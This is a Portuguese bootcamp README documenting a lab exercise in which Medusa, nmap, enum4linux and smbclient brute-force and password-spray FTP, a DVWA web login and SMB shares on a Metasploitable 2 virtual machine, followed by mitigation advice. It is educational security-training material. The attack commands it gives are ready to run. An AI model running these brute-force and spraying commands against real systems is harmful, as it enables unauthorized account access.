# 🛡️ Simulando Ataques de Força Bruta com Medusa e Kali Linux

![Kali Linux](https://img.shields.io/badge/Kali_Linux-557C94?style=for-the-badge&logo=kalilinux&logoColor=white)
![Security](https://img.shields.io/badge/Cybersecurity-Ethical_Hacking-red?style=for-the-badge)
![Status](https://img.shields.io/badge/Status-Concluído-brightgreen?style=for-the-badge)
![DIO](https://img.shields.io/badge/Santander_Bootcamp-DIO-orange?style=for-the-badge)

Projeto prático desenvolvido para o desafio **Santander | Cibersegurança do Zero à Prática** (DIO). O objetivo deste laboratório é demonstrar, na prática, como credenciais fracas e serviços mal configurados podem ser explorados em ambientes de rede, além de apresentar medidas de defesa e mitigação.

> ⚠️ **Aviso Legal:** Todos os testes e comandos documentados neste repositório foram executados exclusivamente em ambiente virtualizado, isolado (`Host-Only`) e controlado para fins estritamente educacionais.

---

## 🖥️ Ambiente e Resumo dos Cenários

Laboratório configurado no **Oracle VirtualBox** em rede isolada (**Host-Only**):
* **Máquina Atacante:** Kali Linux
* **Máquina Alvo:** Metasploitable 2 (`IP: 192.168.56.101`)

| Cenário | Serviço / Alvo | Porta | Ferramenta | Técnica |
| :--- | :--- | :--- | :--- | :--- |
| **1** | FTP (`vsftpd`) | `21` | Medusa (`-M ftp`) | Força bruta com wordlist |
| **2** | Formulário Web (DVWA) | `80` | Medusa (`-M http`) | Tentativa automatizada em login POST |
| **3** | Compartilhamento SMB | `139 / 445` | `enum4linux`, Medusa (`smbnt`), `smbclient` | Enumeração + *Password Spraying* |

### Reconhecimento e Conectividade
```bash
ping -c 3 192.168.56.101
nmap -sV -p 21,22,80,139,445 192.168.56.101
```

---

## Cenário 1: Ataque de Força Bruta no FTP (Porta 21)

Listas utilizadas: `wordlists/users.txt` e `wordlists/pass.txt`.

```bash
medusa -h 192.168.56.101 -U wordlists/users.txt -P wordlists/pass.txt -M ftp -t 6
ftp 192.168.56.101
```

---

## Cenário 2: Automação em Formulário de Login Web (DVWA)

Teste automatizado contra o formulário de login do **DVWA** (`192.168.56.101/dvwa/login.php`):

```bash
medusa -h 192.168.56.101 -U wordlists/users.txt -P wordlists/pass.txt -M http \
  -m PAGE:'/dvwa/login.php' \
  -m FORM:'username=^USER^&password=^PASS^&Login=Login' \
  -m 'FAIL=Login failed' -t 6
```

---

## Cenário 3: Enumeração SMB e Password Spraying

Listas utilizadas: `wordlists/smb_users.txt` e `wordlists/senhas_spray.txt`.

```bash
enum4linux -a 192.168.56.101 | tee enum4.txt
less enum4.txt
medusa -h 192.168.56.101 -U wordlists/smb_users.txt -P wordlists/senhas_spray.txt -M smbnt -t 2 -T 50
smbclient -L //192.168.56.101 -U msfadmin
```

---

## 🛡️ Recomendações de Prevenção e Mitigação

* **Senhas fortes e únicas:** Evitar senhas padrão (`msfadmin`, `admin`, `123456`) e exigir senhas robustas.
* **MFA (Autenticação Multifator):** Exigir segundo fator em acessos críticos e administrativos.
* **Bloqueio de tentativas e Rate Limiting:** Limitar tentativas repetidas de login em serviços e páginas web.
* **Hardening de serviços:** Preferir protocolos seguros (como SFTP em vez de FTP), desativar SMBv1 e restringir enumeração anônima.
* **Monitoramento de logs:** Acompanhar falhas repetidas de autenticação para identificar tentativas de força bruta.
